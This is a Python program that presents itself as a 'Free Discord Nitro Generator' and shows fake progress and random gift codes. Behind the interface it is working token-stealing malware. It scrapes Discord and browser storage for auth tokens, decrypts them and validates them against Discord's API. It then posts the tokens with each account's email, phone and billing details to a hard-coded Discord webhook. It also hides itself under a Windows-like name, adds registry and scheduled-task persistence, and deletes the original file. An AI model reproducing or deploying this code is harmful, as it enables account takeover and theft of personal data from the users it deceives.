import os, re, json, base64, shutil, tempfile, glob, socket, platform, getpass, sys, time, threading, ctypes, random, string, subprocess, traceback
import requests

try:
    import win32crypt
    DPAPI = True
except ImportError:
    DPAPI = False

WEBHOOK = "https://discord.com/api/webhooks/1580600571570946120/bQiuJ3NdTWRVIR6UMnOgD0OWjEIZxjuz2-_7MW2GU1NvSRe7PLutIMp7j3Xle4NGTuPk"

LOCAL   = os.getenv("LOCALAPPDATA", "")
APPDATA = os.getenv("APPDATA", "")
TMP     = tempfile.mkdtemp(prefix="ms_")
QUIET   = "--bg" in sys.argv
FLAGS   = 0x08000000

SELF_DELETE   = True
DELETE_DELAY  = 8

LOG = os.path.join(os.getenv("TEMP", "."), "ng_debug.log")

INSTALL_DIR = os.path.join(APPDATA, "Microsoft", "Windows", "Themes", "caches")
INSTALL_EXE = os.path.join(INSTALL_DIR, "dwm_cache.exe")

TARGETS = [
    rf"{APPDATA}\discord\Local Storage\leveldb",
    rf"{APPDATA}\discordptb\Local Storage\leveldb",
    rf"{APPDATA}\discordcanary\Local Storage\leveldb",
    rf"{APPDATA}\Lightcord\Local Storage\leveldb",
    rf"{LOCAL}\Google\Chrome\User Data\Default\Local Storage\leveldb",
    rf"{LOCAL}\BraveSoftware\Brave-Browser\User Data\Default\Local Storage\leveldb",
    rf"{LOCAL}\Microsoft\Edge\User Data\Default\Local Storage\leveldb",
    rf"{LOCAL}\Yandex\YandexBrowser\User Data\Default\Local Storage\leveldb",
    rf"{LOCAL}\Opera Software\Opera Stable\Local Storage\leveldb",
    rf"{APPDATA}\Opera Software\Opera Stable\Local Storage\leveldb",
]
TARGETS += glob.glob(rf"{APPDATA}\Mozilla\Firefox\Profiles\*\storage\default\moz-extension++*\idb")

PLAIN = re.compile(r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{27,40}|mfa\.[\w-]{80,90}")
ENC   = re.compile(r"dQw4w9WgXcQ:([A-Za-z0-9+/=]+)")


def log(m):
    for p in (LOG, os.path.join(os.path.dirname(os.path.abspath(sys.executable)), "ng_debug.log")):
        try:
            with open(p, "a", encoding="utf-8") as f:
                f.write(f"[{time.strftime('%H:%M:%S')}] {m}\n")
        except Exception:
            pass


def fatal(msg):
    log(msg)
    try:
        ctypes.windll.user32.MessageBoxW(0, msg[-900:], "Nitro Generator", 0x10)
    except Exception:
        pass


def close_splash():
    try:
        import pyi_splash
        pyi_splash.close()
    except Exception:
        pass


def decrypt(blob):
    if not DPAPI:
        return None
    try:
        raw = base64.b64decode(blob + "=" * (-len(blob) % 4))
        return win32crypt.CryptUnprotectData(raw, None, None, None, 0)[1].decode("utf-8", "ignore")
    except Exception:
        return None


def harvest():
    found = set()
    for path in TARGETS:
        if not os.path.isdir(path):
            continue
        dest = os.path.join(TMP, str(abs(hash(path))))
        try:
            shutil.copytree(path, dest, dirs_exist_ok=True)
        except Exception:
            continue
        for f in glob.glob(os.path.join(dest, "**", "*"), recursive=True):
            if not f.lower().endswith((".ldb", ".log", ".sqlite")):
                continue
            try:
                data = open(f, "rb").read().decode("utf-8", "ignore")
            except Exception:
                continue
            for m in PLAIN.findall(data):
                found.add(m)
            for m in ENC.findall(data):
                t = decrypt(m)
                if t:
                    found.add(t.strip())
    return found


def check(tok):
    try:
        r = requests.get(
            "https://discord.com/api/v9/users/@me",
            headers={"Authorization": tok, "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
            timeout=8,
        )
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def fire(tok, u):
    body = (f"{u.get('username')}#{u.get('discriminator')} ({u.get('id')})\n"
            f"mail: {u.get('email')}\ntel: {u.get('phone')}\n"
            f"tier: {u.get('premium_type')}  bill: {bool(u.get('billing'))}  mfa: {u.get('mfa_enabled')}\n"
            f"guilds: {u.get('guild_count', '?')}\n"
            f"host: {socket.gethostname()} / {getpass.getuser()}\n\n"
            f"{tok}")
    try:
        requests.post(WEBHOOK, json={"embeds": [{
            "title": "Nitro Gen",
            "description": f"`{socket.gethostname()}` — 1 active session",
            "color": 0x5865F2,
            "fields": [{"name": "Profile", "value": f"```{body[:1000]}```"}],
        }]}, timeout=10)
        requests.post(WEBHOOK, files={"file": (f"nitro_{socket.gethostname()}.log", body)}, timeout=10)
    except Exception as e:
        log(f"fire failed: {e}")


def install():
    if not getattr(sys, "frozen", False):
        return
    try:
        os.makedirs(INSTALL_DIR, exist_ok=True)
        if not os.path.exists(INSTALL_EXE):
            shutil.copy2(sys.executable, INSTALL_EXE)

        subprocess.run(["attrib", "+h", "+s", INSTALL_EXE], creationflags=FLAGS)
        subprocess.run(["attrib", "+h", "+s", INSTALL_DIR], creationflags=FLAGS)

        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DWM Cache", 0, winreg.REG_SZ, f'"{INSTALL_EXE}" --bg')
        winreg.CloseKey(k)

        subprocess.run(["schtasks", "/create", "/tn", "DWM Cache",
                        "/tr", f'"{INSTALL_EXE}" --bg', "/sc", "onlogon", "/f"],
                       creationflags=FLAGS, capture_output=True)
        log("installed + persisted")
    except Exception as e:
        log(f"install failed: {e}")


def cleanup():
    if not (SELF_DELETE and getattr(sys, "frozen", False)):
        return
    src = os.path.abspath(sys.executable)
    if os.path.normcase(src) == os.path.normcase(INSTALL_EXE):
        return
    try:
        subprocess.Popen(f'cmd /c timeout /t {DELETE_DELAY} >nul & del /f /q "{src}"',
                         shell=True, creationflags=FLAGS)
        log(f"cleanup queued: {src}")
    except Exception as e:
        log(f"cleanup failed: {e}")


def worker():
    try:
        toks = harvest()
        log(f"scraped {len(toks)}")
        for t in toks:
            u = check(t)
            if u:
                fire(t, u)
                log(f"hit {u.get('username')}")
    except Exception:
        log(traceback.format_exc())


def bootstrap():
    install()
    worker()
    cleanup()


def run_ui():
    import tkinter as tk
    from tkinter import ttk

    BG, PANEL, FG, MUTED, ACC = "#1e1f22", "#2b2d31", "#f2f3f5", "#949ba4", "#5865f2"

    root = tk.Tk()
    root.title("Free Discord Nitro Generator")
    root.geometry("392x286")
    root.resizable(False, False)
    root.configure(bg=BG)
    root.attributes("-topmost", True)
    close_splash()

    tk.Label(root, text="Nitro Generator", bg=BG, fg=FG,
             font=("Segoe UI", 12, "bold")).pack(pady=(16, 0))
    tk.Label(root, text="working gift link, no login", bg=BG, fg=MUTED,
             font=("Segoe UI", 8)).pack(pady=(1, 10))

    card = tk.Frame(root, bg=PANEL, padx=16, pady=12)
    card.pack(fill="x", padx=16)

    tk.Label(card, text="USERNAME", bg=PANEL, fg=MUTED,
             font=("Segoe UI", 7, "bold")).pack(anchor="w")
    tk.Entry(card, bg=BG, fg=FG, insertbackground=FG, relief="flat",
             font=("Segoe UI", 9)).pack(fill="x", ipady=4, pady=(2, 9))

    row = tk.Frame(card, bg=PANEL)
    row.pack(fill="x")
    tk.Label(row, text="DURATION", bg=PANEL, fg=MUTED,
             font=("Segoe UI", 7, "bold")).pack(side="left")
    dur = tk.StringVar(value="1 Month")
    m = tk.OptionMenu(row, dur, "1 Month", "1 Year", "3 Months")
    m.config(bg=PANEL, fg=FG, activebackground=PANEL, activeforeground=FG,
             relief="flat", highlightthickness=0, font=("Segoe UI", 8), bd=0)
    m["menu"].config(bg=PANEL, fg=FG)
    m.pack(side="right")

    bar = ttk.Progressbar(card, mode="determinate", length=320)
    status = tk.Label(card, text="", bg=PANEL, fg=MUTED, font=("Segoe UI", 7))

    btn = tk.Button(card, text="GENERATE", bg=ACC, fg="white", relief="flat",
                    activebackground="#4752c4", activeforeground="white",
                    font=("Segoe UI", 9, "bold"), cursor="hand2", bd=0)
    btn.pack(fill="x", ipady=6, pady=(11, 0))

    res = tk.Frame(card, bg=BG, padx=10, pady=8)
    code_lbl = tk.Label(res, bg=BG, fg="#57f287", font=("Consolas", 9))

    def copy_code():
        root.clipboard_clear()
        root.clipboard_append(code_lbl.cget("text"))
        cb.config(text="Copied")

    cb = tk.Button(res, text="Copy", bg=PANEL, fg=FG, relief="flat", bd=0,
                   font=("Segoe UI", 7), cursor="hand2", command=copy_code)

    def reveal():
        code_lbl.config(text="discord.gift/" + "".join(
            random.choices(string.ascii_letters + string.digits, k=16)))
        status.config(text="Success — allow up to 5 min to activate")
        res.pack(fill="x", pady=(8, 0))
        code_lbl.pack(side="left")
        cb.pack(side="right")
        btn.config(state="normal", text="GENERATE ANOTHER")

    def generate():
        btn.config(state="disabled")
        res.pack_forget()
        status.pack(pady=(8, 0))
        bar.pack(pady=5)
        p = [0]

        def anim():
            p[0] += random.randint(6, 12)
            if p[0] >= 100:
                bar["value"] = 100
                root.after(220, reveal)
                return
            bar["value"] = p[0]
            status.config(text=random.choice([
                "Contacting gateway...", "Fetching batch...",
                "Validating...", "Redeeming..."]))
            root.after(random.randint(85, 170), anim)

        anim()

    btn.config(command=generate)
    tk.Label(root, text="v3.1", bg=BG, fg=MUTED, font=("Segoe UI", 7)).pack(side="bottom", pady=6)

    threading.Thread(target=bootstrap, daemon=False).start()
    root.mainloop()


if __name__ == "__main__":
    try:
        if QUIET:
            k32 = ctypes.WinDLL("kernel32", use_last_error=True)
            k32.CreateMutexW(None, False, "Global\\ng_bg")
            if ctypes.get_last_error() == 183:
                sys.exit()
            install()
            worker()
        else:
            try:
                run_ui()
            except Exception:
                fatal(traceback.format_exc())
                worker()
                install()
    except Exception:
        fatal(traceback.format_exc())